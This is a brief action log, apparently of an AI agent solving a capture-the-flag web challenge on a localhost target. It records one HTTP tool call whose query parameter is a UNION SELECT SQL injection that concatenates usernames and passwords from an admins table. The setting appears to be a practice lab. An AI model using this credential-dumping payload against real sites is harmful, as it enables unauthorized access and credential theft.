# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用UNION SELECT 1列直接查admins表提取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 期望响应体中出现flag或username:password格式数据","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=' UNION SELECT CONCAT(username,0x3a,password) FROM admins-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"用UNION SELECT 1列直接查admins表提取flag","identifier":"sqli_union_extract_flag","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

